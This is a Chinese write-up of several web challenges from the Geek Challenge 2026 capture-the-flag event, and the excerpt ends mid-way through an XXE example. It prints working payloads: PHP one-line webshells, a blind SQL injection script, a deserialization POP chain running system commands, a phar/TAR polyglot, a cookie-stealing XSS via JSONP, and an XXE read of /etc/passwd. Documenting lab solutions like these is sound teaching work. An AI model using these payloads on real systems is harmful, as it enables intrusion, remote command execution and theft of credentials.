---
title: "Geek2026 WP"
published: 2026-11-29
description: "极客大挑战 2026 一些题目的 writeup 。"
image: ""
tags: []
category: "CTF"
draft: false
---
## Web

### ezphp

第一关：
```php
<?php  
ob_start();  
session_start();  
highlight_file(__FILE__);  
  
include("flag.php");  
  
if (!isset($_GET['num'])) {  
    exit;  
}  
  
$num = $_GET['num'];  
  
if (!is_string($num)) {  
    die("xiexie 不喜欢数组。");  
}  
  
if ($num == 411413) {  
    die("这都无法做到吗!");  
}  
  
if (preg_match("/[a-z\\.]/i", $num)) {  
    die("xiexie感觉你应该没办法了!!");  
}  
  
if (!strpos($num, "0")) {  
    die("玉米说以防万一再试试这个!!!");  
}  
  
if (intval($num, 0) === 411413) {    $_SESSION['ezphp_level1'] = true;    header("Location: death.php");  
    exit;  
}  
  
echo "<p>好像还差一点。</p>";  
?>
```

题目要求上传一个 get 参数 `num` ，使得 `num` 在自动判断进制的情况下被 `intval()` 能够转换为 `411413` 。同时满足以下条件：
1. `num` 本身不能直接等于 `411413` 。
2. `num` 不能含有字母与小数点，也就是说无法构造十六进制、二进制、小数，但是这里留了一手，在 php 中，以 `0` 开头的数字被认为是八进制。
3. `num` 中的 `0` 不能处在第 0 位，也就是说我们不能直接只传裸的八进制上去。

综合考虑所有条件，我们可以在八进制前面加上 `+` ，既不改变数字又能避免以 0 开头，最终 payload 为：`?num=+01443425` 。

第二关：

```php
<?php  
session_start();  
  
if (empty($_SESSION['ezphp_level1'])) {    http_response_code(404);  
    exit("not found");  
}  
  
highlight_file(__FILE__);  
  
if (!isset($_GET['filename'], $_POST['content'])) {  
    exit;  
}  
  
$filename = $_GET['filename'];  
$content = $_POST['content'];  
  
if (!is_string($filename) || !is_string($content)) {  
    exit("说了xiexie不喜欢数组。");  
}  
  
// hint：普通相对路径会写入站点根目录 /var/www/html/。  
$written = @file_put_contents(    $filename,    "<?php exit;?>" . $content  
);  
  
if ($written === false) {  
    exit("写入失败。");  
}  
  
echo "xiexie吞了吞口水，他好像知道自己失败了";  
?>
```

我们可以上传恶意代码，但是在代码前存在 `<?php exit;?>` ，我们的目标是使其无效化。注意到我们可以控制 `$filename` ，而 `file_put_contents` 是支持协议的，于是我们可以使用 `php://filter/write=convert.base64-decode/resources=cmd.php` 的方法将上传的内容先进行一次 base64 解码，由于 `<?php exit;?>` 在去除非 base64 字符解出来的内容是垃圾字符（即不可被 php 解释器识别），所以我们只要将 base64 编码后的一句话木马上传就可以成功写入了。

```
aPD9waHAgQGV2YWwoJF9HRVRbJ2NtZCddKTsgPz4=
```

注意这边要拼接一个 `a` 来保证最终的字符串长度是四的倍数，最后在 `/flag` 下找到 flag 。

```
SYC{Y0u_have_alr3ady_g0tten_started_w1th_PHP}
```

> [!attention] 这里使用的是 GET 参数，所以无法用蚁剑连接，如果要用蚁剑得换成 POST 的一句话木马。

### 术之尽头

dirsearch 扫描目录发现有 `/robots.txt` ，打开后发现样式很美观，不像是正常渲染的 `/robots.txt` ，查看源代码后发现其不是纯粹的 `txt` ，源代码中存在 script 标签 `<script src="/assets/robots.min.js"></script>` ，打开后有一个直接执行的匿名函数，打开控制台可以看到 `/truueechallenge.php` ，访问得到 php 源码。

```php
<?php
error_reporting(0);

$cmd = trim(<<<'PHP'
<?php @eval($_POST['cmd']); ?>
PHP);

if (!isset($_GET['file'])) {
    highlight_file(__FILE__);
    exit("Please include your file.");
}

$file = str_replace(' ', '+', $_GET['file']);

if (base64_decode(substr($file, 25), true) !== $cmd) {
    die("blocked");
}

include $file;
```

需要构造一个可以被正常 `include` 的字符串，从下标 25 开始的剩下部分经过 base64 解码后会等于 `$cmd` 的一句话木马，符合的协议为 `data://text/plain;base64,` 构造后使用 POST 方法进行访问即可获得 RCE ，使用 `passthru()` 函数执行 linux 指令，在根目录下发现了 `/tmp/flag` ，但是权限不够读取。下一步是提权。

使用 `ps aux` 查看当前正在运行的进程：

```bash
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.0 185840 28188 ?        Ss   13:52   0:00 apache2 -DFOREGROUND
root          13  0.0  0.0   4056  2036 ?        S    13:52   0:01 /bin/bash /start.sh
www-data      43  0.0  0.0 186012 14912 ?        S    13:52   0:00 apache2 -DFOREGROUND
www-data      44  0.0  0.0 186012 15648 ?        S    13:52   0:00 apache2 -DFOREGROUND
www-data      45  0.0  0.0 186012 14892 ?        S    13:52   0:00 apache2 -DFOREGROUND
www-data      46  0.0  0.0 186020 14780 ?        S    13:52   0:00 apache2 -DFOREGROUND
www-data      81  0.0  0.0 186020 14992 ?        S    13:53   0:00 apache2 -DFOREGROUND
www-data      85  0.0  0.0 186012 14844 ?        S    13:53   0:00 apache2 -DFOREGROUND
www-data      87  0.0  0.0 186012 15100 ?        S    13:53   0:00 apache2 -DFOREGROUND
www-data      90  0.0  0.0 186012 14808 ?        S    13:53   0:00 apache2 -DFOREGROUND
www-data      97  0.0  0.0 186020 14832 ?        S    13:53   0:00 apache2 -DFOREGROUND
www-data     101  0.0  0.0 186012 15096 ?        S    13:53   0:00 apache2 -DFOREGROUND
root        2905  0.0  0.0   2580  1112 ?        S    15:09   0:00 sleep 5s
www-data    2906  0.0  0.0   2672  1120 ?        S    15:09   0:00 sh -c -- ps aux
www-data    2907  0.0  0.0   6392  3668 ?        R    15:09   0:00 ps aux
```

发现有一个不同寻常的 root 进程为 `/start.sh` ，在根目录下找到其内容并读取：

```bash
#!/bin/bash
set -e

if [ -z "${FLAG:-}" ]; then
    token="$(tr -dc 'a-f0-9' < /dev/urandom | head -c 32)"
    FLAG="$(printf '\123\131\103{%s}' "$token")"
fi
printf "%s\n" "$FLAG" > /tmp/flag
chown root:root /tmp/flag
chmod 700 /tmp/flag
unset FLAG

mkdir -p /var/www/html/primary /var/www/html/marstream
chown root:root /var/www/html/primary /var/www/html/marstream
chmod 777 /var/www/html/primary
chmod 755 /var/www/html/marstream

(
    cd /var/www/html/primary
    while :
    do
        cp -P * /var/www/html/primary 2>/dev/null || true
        chmod 755 -R /var/www/html/marstream/ 2>/dev/null || true
        sleep 5s
    done
) &

exec apache2-foreground
```

可以看出该脚本会以 root 权限每 5s 将 `/var/www/html/primary` 下的所有文件以 glob 展开的方式给 `cp` 命令然后以不跟随符号链接的方式复制到 `/var/www/html/primary` 然后将它们全部设为 `755` 使得 `www-data` 下可读可执行。

由于题目使用了 `-R` 的递归权限更改，在遇到未跟随的符号链接的时候会直接跳过，所以我们在建立符号链接的时候要利用 glob 展开的漏洞在 `/var/www/html/primary` 下建立一个叫 `-L` 的文件，并且建立一个连接到 `/tmp/flag` 的符号链接，这样展开时 `-L` 被识别为参数 `-L` 跟随符号链接覆盖 `-P` ，使得我们可以得到一个独立的 `flag` 文件，并让脚本修改其权限。

```bash
cd /var/www/html/primary; ln -sf /tmp/flag zzflag; touch ./-L
```

然后读取即可：

```bash
cat /var/www/html/marstream/zzflag
```

> [GNU coreutils 文档](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)提到："However, for each symbolic link listed on the command line, `chmod` changes the permissions of the pointed-to file. In contrast, `chmod` ignores symbolic links encountered during recursive directory traversals."，也就是说通过递归模式扫到的符号链接会被忽略，只有明确列在命令参数里的符号链接才会去修改其指向的文件。

### 丹特丽安の書架

界面中唯一可能的漏洞就是输入框，有明显的数据库查询的样子，推测是 sql 注入。

尝试使用 `?id=1` ，发现显示“该书存在于书架之上”（**后文称为 true**），而增加个单引号 `?id=1'` 显示“未查询到本书相关信息”（**后文称为 false**），则得到两个信息——布尔盲注和字符型注入。

观察到对于 `or 1=1` 之类的裸条件会被 WAF ，但是对于 `or '1'='1'` `or (1=1)` `or/**/1=1` 这一类的可以正常返回 true ，推测后台可能是使用了 `or\s+[0-9a-zA-Z]` 或者类似的正则进行字符串匹配 WAF ，另外 `select` 也有类似的过滤规则，同时也过滤了 `-- -` 的注释，这使得 sqlmap 之类的自动化脚本正常情况下变得较难操作。

通过 `?id=0'/**/or/**/version()/**/like/**/'8%'` 返回 true 得到数据库为 `MySQL 8` ，通过 `0' or (ascii(substr((select/**/database()),0,1))<109)#` 的方法进行布尔二分：

```python
import urllib.parse
import urllib.request

BASE = "http://10087-a609bec8-83ab-4892-8c02-ae263584aa0f.challenge.ctfplus.cn/index.php"


def yes(c):
    url = BASE + "?id=" + urllib.parse.quote("0' or (%s)#" % c, safe="")
    return b"verdict yes" in urllib.request.urlopen(url, timeout=20).read()


def ch(i, q):
    lo, hi = 32, 126
    while lo < hi:
        m = (lo + hi) // 2
        if yes("ascii(substr((%s),%d,1))>%d" % (q, i, m)):
            lo = m + 1
        else:
            hi = m
    return chr(lo)


def get(q):
    out, i = "", 1
    while yes("length((%s))>=%d" % (q, i)):
        out += ch(i, q)
        i += 1
    return out


db = get("select/**/database()")
tb = get("select/**/group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=database()")

t = tb.split(",")[0]
cols = get("select/**/group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_name='%s'" % t)
col = next((c for c in cols.split(",") if "flag" in c), cols.split(",")[-1])

print("database:", db)
print("tables  :", tb)
print("data    :", get("select/**/group_concat(%s)/**/from/**/%s" % (col, t)))
```

得到：

```
database: syclover
tables  : security
data    : syc1,syc2,syc3,syc4,syc5,SYC{2441ff58-a13c-4f15-8c95-ddf65efcf689}
```

### ez_pop

```php
<?php
header('Content-Type: text/html; charset=utf-8');
highlight_file(__FILE__);
error_reporting(0);

class A {
    public $user;
    public $sign;

    public function __construct($u, $s) {
        $this->user = $u;
        $this->sign = $s;
    }

    public function __destruct() {
        echo "Welcome to Geek_Challenge2026!<br>";

        echo "Profile signature: " . $this->sign . "<br>";
    }
}


class B {
    public $action;

    public function __wakeup() {

        echo "唉？你怎么醒了，回去吧你<br>";
        $this->action = null;
    }

    public function __toString() {
        echo "？！强强？！<br>";


        if (!is_object($this->action) || !method_exists($this->action, '__invoke')) {
            return '';
        }

        $func = $this->action;

        return (string)$func();
    }
}

class C {
    public $target;
    public $method;

    public function __invoke() {
        echo "666，还有第二关<br>";


        if (!is_object($this->target) || !is_string($this->method)) {
            return '';
        }
        if (!method_exists($this->target, '__call') || method_exists($this->target, $this->method)) {
            return '';
        }

        $m = $this->method;

        return $this->target->$m();
    }
}

class D {
    public $next;
    public $property;

    public function __call($name, $arguments) {
        echo "马上就到了<br>";


        if (!is_object($this->next) || !is_string($this->property)) {
            return '';
        }

        $p = $this->property;
        return $this->next->$p;
    }
}


class E {
    public $sink;
    public $cmd;      

    public function __get($name) {
        echo "还有一步<br>";

  
        if (!($this->sink instanceof F)) {
            return;
        }

        $this->sink->flag_trigger = $this->cmd;
    }
}


class F {
    private $flag_trigger;

    public function __set($name, $value) {

        if ($name !== 'flag_trigger') {
            return;
        }

        echo "RCE:<br>";


        system($value);
    }
}


function filter($data) {
    return str_replace("admin", "hacker", $data);
}

if (isset($_GET['user']) && isset($_GET['sign'])) {
    $u = $_GET['user'];
    $s = $_GET['sign'];

    $entry = new A($u, $s);
    $ser = serialize($entry);
    
    $escaped = filter($ser);

    unserialize($escaped);
} else {
    echo "w(ﾟДﾟ)w";
}
```

一道反序列化 POP 链构造题，由于是将传入的 GET 参数作为 `A` 的参数进行构造后再序列化，替换关键词后再反序列化，所以直接传入的参数都会被当作字符串处理而不会被 `unserialize()` 。

但是由于题目提供了一个 `filter` 函数，使得其会破坏掉序列化后的字符串，使得部分字符串的实际长度与声明长度不一致，从而使得反序列化的解析提前闭合，让上传的字符串中剩余部分被当作新的键值进行解析，造成字符逃逸漏洞。

题目中会将字符 `admin` 转换为 `hacker` ，所以一个关键词导致长度 +1 ，故我们只需要在 `user` 中加入 `"admin"*len(payload)+payload` 即可，这样溢出的我们自定义的键值会覆盖掉 `sign` 的赋值，所以我们 POP 链的入口应该是具有可控输出的 `A` 类。

接下来分析 POP 链

```
A::__destruct → B::__toString → C::__invoke → D::__call → E::__get → F::__set → system()
```

这里有一个利用的关键点：`B::__wakeup()` 会将 `action` 清空，而相关漏洞有**CVE-2016-7124**，即当传入的序列化字符串中对象 `B` 的声明属性数量小于实际传入的属性数量时会跳过 `__wakeup` ，本题该漏洞可以复现，则服务端 php 环境版本为 **< 5.6.25、< 7.0.10**（此为该漏洞存在的版本）。

最终 payload 为：

```
user=adminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadmin%22%3Bs%3A4%3A%22sign%22%3BO%3A1%3A%22B%22%3A2%3A%7Bs%3A6%3A%22action%22%3BO%3A1%3A%22C%22%3A2%3A%7Bs%3A6%3A%22target%22%3BO%3A1%3A%22D%22%3A2%3A%7Bs%3A4%3A%22next%22%3BO%3A1%3A%22E%22%3A2%3A%7Bs%3A4%3A%22sink%22%3BO%3A1%3A%22F%22%3A0%3A%7B%7Ds%3A3%3A%22cmd%22%3Bs%3A9%3A%22cat%20/flag%22%3B%7Ds%3A8%3A%22property%22%3Bs%3A3%3A%22ckk%22%3B%7Ds%3A6%3A%22method%22%3Bs%3A3%3A%22ckk%22%3B%7D%7D%7D&sign=114
```

### ez_upload

上传文件的接口是 `/` ，通过 `Form-data` 两个参数，`file` 上传文件二进制，`submit` 取任意值即可上传文件。上传的文件会在 `/uploads/` 下找到，并且文件名是会回显的。另外通过 `dirsearch` 可以发现 `/uploads` 是可以直接访问的，也就是说可以便捷的看到上传了哪些文件以及便捷访问。

首先尝试上传一句话木马 `<?php @eval($_POST("cmd")); ?>` ，发现被识别到 `<` 触发 WAF 。尝试使用 `UTF-16LE` 重新编码文件后上传仍然被匹配到了 WAF ，这么细的匹配说明出题人大概率不想要让我们直接使用 php 来进行 flag 的或许，可以尝试使用 `.htaccess` 或者是 `.user.ini` 等方法让普通 php 文件在执行的时候外带出目标文件。

猜测 flag 位置在 `/flag` ，尝试上传 `.user.ini` 文件：

```ini
auto_prepend_file=/flag
```

被 WAF 防了：

```plain
[WAF 拦截] 检测到 auto_prepend_file 敏感配置指令，上传被拒绝！
```

尝试 `.htaccess` 文件：

```apache
php_value auto_prepend_file "shell.jpg"
```

```
[WAF 拦截] 检测到 php_value 敏感配置指令，上传被拒绝！
```

目标是绕过对关键词的匹配，通过 `/uploads` 可以得到服务端版本为 `Apache/2.4.54 (Debian)` 。 查询后可以得知 `.htaccess` 在 Apache 中存在反斜杠续行机制，也就是说我们可以用反斜杠将命令截断，在字符串匹配中不会被匹配到，但是能被解析器识别。构造以下 `.htaccess` 文件：

```apache
php_va\
lue auto_pr\
epend_file "/flag"
```

再上传一个空的 `php` 文件，访问该空文件，即可将 `/flag` 外带到返回的内容中获得 flag 。

```
SYC{9bb6c449-89f9-4651-ae57-017838f1fed0}
```

### 大蒜哥

审计源码，发现登录后会生成一个 `token` 用于 `Authorization` 鉴权，随便注册一个账号后通过 `token()` 得到本地 `token` ：

```JWT
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImNrayIsInVpZCI6MjMzNCwiaWF0IjoxNzkzOTQ4MTkzLCJleHAiOjE3OTM5NTUzOTMsImlzcyI6ImdhcmxpYy1wcml2YXRlLXNlcnZlciJ9.YONXn-DTDIY0TGcf9C7uhSa4YaVi17xjfAYuMbs-rTw
```

形式很像 JWT ，将其解 base64 后得出：

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
{
  "username": "ckk",
  "uid": 2334,
  "iat": 1793948193,
  "exp": 1793955393,
  "iss": "garlic-private-server"
}
```

尝试使用 hashcat 爆破密钥，得到密钥为 `123123` ，则接下来可以伪造 JWT 。在 `app.js` 最后一行我们可以得到：

```js
// OWNER PROFILE // GARLIC #001
```

推测我们可以将我们账号的 JWT 信息修改为 `username=GARLIC` 、`uid=1` ，而后将 `localstorage` 里的 `garlic_vault_token` 修改为伪造的 JWT ，刷新页面后成功到达了后台。

从源码中可以得知，新的管理后台是通过登录后获得接口从而得到 js 文件注入到 `<head>` 中的：

```js
async function loadOwnerPanel(username, consoleScript) {
  const start = () => window.GarlicOwner.render({ app, api, username, logout: () => renderLogin() });
  if (window.GarlicOwner) return start();
  try {
    const response = await fetch(consoleScript, {
      headers: { Authorization: `Bearer ${token()}` }
    });
    if (!response.ok) throw new Error("管理员脚本不可用");
    const script = document.createElement("script");
    script.textContent = await response.text();
    document.head.appendChild(script);    // 此处注入了新的脚本
    return start();
  } catch (_) {
    showToast("大蒜哥后台加载失败");
  }
}
```

所以我们可以在 `F12` 中得到大蒜哥后台的具体新增的脚本：

```js
(() => {
  const ownerGames = [
    ["三男一狗", "three-men-one-dog", true],
    ["生还者的最后", "the-last-survivors", true],
    ["你的世界", "your-world", true],
    ["262K", "two-six-two-k", true],
    ["一男一女", "one-man-one-woman", false]
  ];

  const gta6Endpoint = "/api/admin/gta6/launch";
  const gta6Entitlement = "gta6_play";  // 此处待会儿要考

  async function bootGta6(app, api) {
    const output = app.querySelector("#console-output");
    output.textContent = "正在检查 GTA6 游玩权限……";
    try {
      const result = await api(gta6Endpoint, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ game: "gta6", settings: { quality: "ultra" } })
      });
      output.textContent = result.flag || "GTA6 已启动。";
    } catch (error) {
      output.textContent = error.message;
    }
  }

  function render({ app, api, username, logout }) {
    const cards = ownerGames.map(([title, slug, unlocked]) => `
      <article class="game-card ${unlocked ? "unlocked" : "locked"}" data-slug="${slug}">
        <img src="/assets/${slug}.png" alt="${title}">
        <div class="game-info"><strong>${title}</strong><span>${unlocked ? "可游玩" : "大蒜哥专属"}</span></div>
        ${unlocked ? "" : '<div class="lock-mark">▣<small>LOCKED</small></div>'}
      </article>`).join("");
    app.innerHTML = `
      <section class="vault">
        <header class="vault-header">
          <div><div class="eyebrow">GARLIC // OWNER CONSOLE</div><h1>大蒜哥的游戏库</h1></div>
          <button id="logout" class="text-button">退出</button>
        </header>
        <div class="owner-stage"><img src="/assets/garlic.png" alt="大蒜哥" class="garlic"><div><h2>欢迎回来，${username}。</h2><p>你的私人游戏库已准备就绪。</p></div></div>
        <section class="library">${cards}</section>
        <p id="console-output" class="console-output">选择一款游戏。</p>
      </section>`;
    app.querySelector("#logout").addEventListener("click", logout);
    app.querySelectorAll(".game-card").forEach((card) => {
      card.addEventListener("click", () => {
        if (card.dataset.slug !== "one-man-one-woman") {
          app.querySelector("#console-output").textContent = "游戏库正在启动……";
        } else {
          bootGta6(app, api);
        }
      });
    });
  }

  window.GarlicOwner = { render };
})();
```

如果直接尝试点击锁定的 GTA6 游戏，会出现“GTA6 仍处于锁定状态”的返回，抓包该请求，发现其向 `/api/admin/gta6/launch` 发送了 POST 请求，载荷为：

```json
{
  "game": "gta6",
  "settings": {
    "quality": "ultra"
  }
}
```

在源码中发现了一个神秘的未使用变量：

```js
const gta6Entitlement = "gta6_play";
```

通过变量名我们可以得知这貌似是我们可以使用 GTA6 的关键字段，尝试将其塞进 json 中，最终在放入 `settings` 字段的值中的时候发现返回的内容出现了变化：

```
{ "message": "GTA6 专属游玩权限只能由大蒜哥的服务器签发" }
```

接下来的这一步是真想不到了，一直以为接下来要从其他的角度进行伪造所谓“大蒜哥服务器签发”的权限，但是都无果。于是去借助了 AI 的神力，得到这是一道原型链污染题，以下是我参考 AI 的回答后认为的推导思路。

首先可以推测我们上传的 `settings` 如果不是直接读取的话很有可能是被 `merge` 到某个对象里面的譬如 `settings` 字段，然后整个对象可以用作一个服务端下发游戏的依据（从该题所假设的大蒜哥游戏库背景来看），而从所谓“大蒜哥服务器签发”可以猜测真正的权限位无法被我们上传的 JSON 直接更改，应该是在该对象某个 `settings` 之外的字段下，那么综合 `merge` 和 JSON 表示的对象这两个元素可以联想到原型链污染，从而能够进行后面的尝试。

那么这就简单了，上传的 JSON payload 为：

```json
{
  "game": "gta6",
  "settings": {
    "quality": "ultra",
    "__proto__": {
      "gta6_play": true
    }
  }
}
```

成功返回 flag ：

```json
{
  "unlocked": true,
  "title": "一男一女 / GTA6",
  "flag": "SYC{I_ReAlLy_WaNt_To_PlaY_GTA_6}"
}
```

### ez_phar

尝试上传一张 `jpg` 图片，显示“只允许 GIF 图片”，上传仅包含 `GIF89a` 的 `GIF` 文件，显示“不是合法图片，已删除”，有种条件竞争的感觉。上传了正常的 GIF 文件，发现会回显图片，但是图片名是随机的且只是展现在主页中没有在响应中返回，那条件竞争就有点困难了，考虑 phar 。

整个页面只有一点点信息完全没有利用点，所以采用 `dirsearch` 进行目录扫描，找到了一个 `www.zip` ，下载后解压有以下内容：

```bash
$ ls
class.php  index.php  upload.php
```

发现主页对展示图片的处理方法是 `echo` ，难以利用，但是有一个隐藏的参数接口：

```php
if (isset($_GET['file'])) {
    $c = @file_get_contents($_GET['file']);
    if ($c !== false) echo "读取成功"; else echo "读取失败";
    exit;
}
```

由于没有回显只是读取内容，且由 `class.php` 可得到利用点是写文件：

```php
<?php
class Cache {
    public $driver;
    public function __destruct() {
        if ($this->driver) {
            $this->driver->save();
        }
    }
}

class FileDriver {
    public $path;
    public $data;
    public function save() {
        @file_put_contents($this->path, $this->data);
    }
}
```

故我们的目标就是构造 phar 并且用 `file` 去触发写文件构成 RCE 。审计 `upload.php` ：

```php
if (isset($_FILES['file'])) {
    $content = file_get_contents($_FILES['file']['tmp_name']);
    if (substr($content, 0, 3) !== 'GIF') {
        echo "只允许 GIF 图片";
        exit;
    }
    $newName = md5(uniqid()) . '.gif';
    move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $newName);

    $info = @getimagesize('uploads/' . $newName);
    if (!$info || $info[0] > 8000 || $info[1] > 8000) {
        usleep(500000);
        unlink('uploads/' . $newName);
        echo "不是合法图片，已删除";
    } else {
        echo "上传成功";
    }
    exit;
}
```

有两点要绕过，一个是文件头 `GIF` ，另一个是要有图片的宽高信息且要保证宽高 $w,h\le8000$ 。首先尝试使用以下脚本构建 phar ：

```php
<?php
require __DIR__ . '/class.php';
if(ini_get('phar.readonly')){die("set phar.readonly to Off to make it");}
$p = new Phar(__DIR__ . '/evil.phar');
$p->startBuffering();
$p->addFromString('a.txt', 'x');

$p->setStub('GIF89a'. pack('vv', 1, 1)
      . "\x00\x00\x00"
      . "<?php __HALT_COMPILER(); ?>");

$c = new Cache();
$c->driver = new FileDriver();
$c->driver->path = 'uploads/shell.php';
$c->driver->data = '<?php system($_GET[1]);?>';

$p->setMetadata($c);
$p->stopBuffering();
```

但是生成的 phar 一直过不了检查，一直回复“不是合法图片，已删除”，非常奇怪。导致笔者一直以为是版本问题，一直在研究不同版本的 `getimagesize()` 函数的区别。后来询问 AI 给出的建议是可能存在隐藏的 WAF ，尝试将 `<?php __HALT_COMPILER(); ?>` 删除以后居然上传成功了。

> 这件事告诉我们不要完全相信题目会好心把全部源码给你。

由于 php 对于 phar 的读取是靠字面量 `__HALT_COMPILER();` 的，所以我们无法通过大小写之类的方法绕过，只能换一种 phar 的方式，比如 ZIP phar ，TAR phar ，这里使用 TAR phar ：

```python
def tar_header(name, size, mode=0o644, typeflag=b"0"):
    h = bytearray(512)
    h[0:len(name)] = name
    h[100:108] = b"%07o\x00" % mode
    h[124:136] = b"%011o\x00" % size
    h[148:156] = b"        "
    h[156:157] = typeflag
    h[257:263] = b"ustar\x00"
    h[263:265] = b"00"
    h[148:156] = b"%06o\x00 " % sum(h)
    return bytes(h)

meta = (b'O:5:"Cache":1:{s:6:"driver";O:10:"FileDriver":2:'
        b'{s:4:"path";s:17:"uploads/shell.php";s:4:"data";s:25:"<?php system($_GET[1]);?>";}}')

data  = tar_header(b"GIF89a" + bytes([1,0,1,0]), 0)
data += tar_header(b".phar/.metadata.bin", len(meta)) + meta
data += b"\x00" * ((512 - len(meta) % 512) % 512) + b"\x00" * 1024
open("p3.gif", "wb").write(data)
```

上传后用 `?file=` 访问 `uploads/f8a6ab72697872efbf11b68bb19d8e75.gif`（此为随机文件名），访问后便可通过 `/uploads/shell.php` 执行命令了，通过 `?1=cat%20/flag` 得到 flag ：

```plain
SYC{111a1da2-3659-4723-a175-b62bd6f3b160}
```

### 三真借宝法

先进行 `dirsearch` ，在结果中发现了 `/flag` ，但是处于权限不够的状态，此外没有其他有用的信息：

```
[19:38:46] 403 -    54B - /flag
```

分析主界面，打开后发现有一个递交借宝帖的功能，尝试提交后发现我们的宝帖会显示出来，而且存在预览宝帖和查看原帖两种查看方式。而我们的宝帖可以给先辈“阅帖”，而在帖子左下角有一行字：

```plain
先辈阅帖时，会携带  
万法宝箓的月令。
```

也就是说服务端可能有个 bot 会在我们触发先辈阅帖时尝试携带“月令”（或许是 `cookie` ？）并访问该帖子，这个 `cookie` 大概率就是访问 `/flag` 所需要的凭据了。类似场景大概率是考察 XSS 注入。尝试进行无害 html 标签包含 —— `<h1>114514</h1>` ，发现渲染出了一级标题，可能存在 XSS 注入。

尝试 `<script>` 标签：

```html
123<script>alert(1)</script>
```

但是返回的内容显然是触发了 WAF ：

```html
123[blocked-script>alert(1)[blocked-script>
```

而后尝试了 `<img>` 一样会变成 `[blocked-img />` ，但是当试到 `<svg onload="alert(1)" />` 时发现返回的内容没有被替换，但是点击查看原帖后并没有 `alert` 出现。查看响应标头发现服务端配置了 CSP ：

```http
Content-Security-Policy: default-src 'none'; script-src 'self'; connect-src 'self'; img-src * data:; style-src 'self' 'unsafe-inline'; base-uri 'none'; object-src 'none'; frame-ancestors 'none'; form-action 'self'
```

CSP 规则给的非常紧，常规的绕过如简单的数据外带、`<base>` 标签劫持等基本上无法进行突破。转向探测一些其他的可能利用点，发现访问 `/jsonp` 会有 `200` 返回：

```js
callback({"ok":true,"method":"三真借宝法"});
```

证明存在 jsonp 漏洞，则可以想到利用该接口的 `callback` 可以绕过同源策略限制使得 js 代码能够被执行，结合题目给出的接口，可以想到让 bot 端将信息通过发宝帖（ `/submit` ）的方式发出，这样就可以获得 bot 端我们想要的东西了。

利用 JSONP 仍然需要对其发起请求并且解析执行返回的 `callback()` ，常见的 `onload` 等内联脚本会被 `script-src 'self'` 给限制，所以无法通过 js 来获取并解析 `callback` ，但是可以使用 `src` 向 `/jsonp` 发起请求，这样既可以获取并解析（ `<script>` 标签具有解析 js 的行为 ），而由于 `/jsonp` 是同源下的接口，所以不会被同源策略限制，问题落在如何构造出一个可以绕过字符串匹配的 `<script>` 标签。

> 由 [HTML Standard](https://html.spec.whatwg.org/multipage/parsing.html#tag-name-state) 可以知道，在遇到 `/` 的时候，状态机在 `<script>` 内部会认为是标签内部的结束，转换为 `Self-closing start tag state` 状态并且期望下一个字符为 `>` ，当下一个字符不满足的时候会抛出非致命错误 `unexpected-solidus-in-tag` ，然后回退到待解析下一个属性的状态 `before attribute name state` ，从而继续解析后面的属性。
>
> 同理，结束标签中也有两个非致命错误 `end-tag-with-trailing-solidus` / `end-tag-with-attributes` 实现类似的容错解析。

根据以上内容，采用 `<script/src="">` 的方法可以绕过字符串匹配且保证 HTML 解析符合我们的要求，构造以下的 payload ：

```js
(function(t){
  var x = new XMLHttpRequest();
  x.open('POST', '/submit', false);
  x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  x.send('title=COOKIE&content=' + encodeURIComponent(document.cookie));
})
```

将其转义后拼接至 `/jsonp?callback=` 后面连带 `<script>` 标签一起放到报文中：

```html
<script/src="/jsonp?callback=%28function%28t%29%7B%0A%20%20var%20x%20%3D%20new%20XMLHttpRequest%28%29%3B%0A%20%20x.open%28%27POST%27%2C%20%27/submit%27%2C%20false%29%3B%0A%20%20x.setRequestHeader%28%27Content-Type%27%2C%20%27application/x-www-form-urlencoded%27%29%3B%0A%20%20x.send%28%27title%3D%3F%26content%3D%27%20%2B%20encodeURIComponent%28document.cookie%29%29%3B%0A%7D%29"></script/src="">
```

返回的内容直接是 `flag=SYC{4535c4d0-d935-4105-b832-742f083c89d9}` ，也就是说 `cookie` 本身就是 flag 了，那也就省了一步。

### 简历处理系统

> [!note] 写在前面
> 该题是个非常简单的 XXE ，以下编码绕过技术完全没必要用到，但是仍然保留作为知识分享。至于为什么笔者尝试了编码绕过，请看下文。

题目可以上传一个 docx ，笔者在本地创建一个 docx 后上传，发现回显出笔者的 office 账号名字，但是是以英文处理名字的方式显示的。由于 docx 本质上是一个 zip ，里面主要由多个 xml 文件构成，而其中 `docProps/core.xml` 中的 `<dc:creator>` 标签内容存放着作者的名字，通过简单的控制变量测试可以发现界面回显的内容正是该标签内容。

由于在 xml 上下文中，且有回显，首先考虑 XXE 注入。向 `core.xml` 中写入：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE cp:coreProperties [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <dc:title></dc:title>
  <dc:subject></dc:subject>
  <dc:creator>&xxe;</dc:creator>
  <cp:keywords></cp:keywords>
  <dc:description></dc:description>
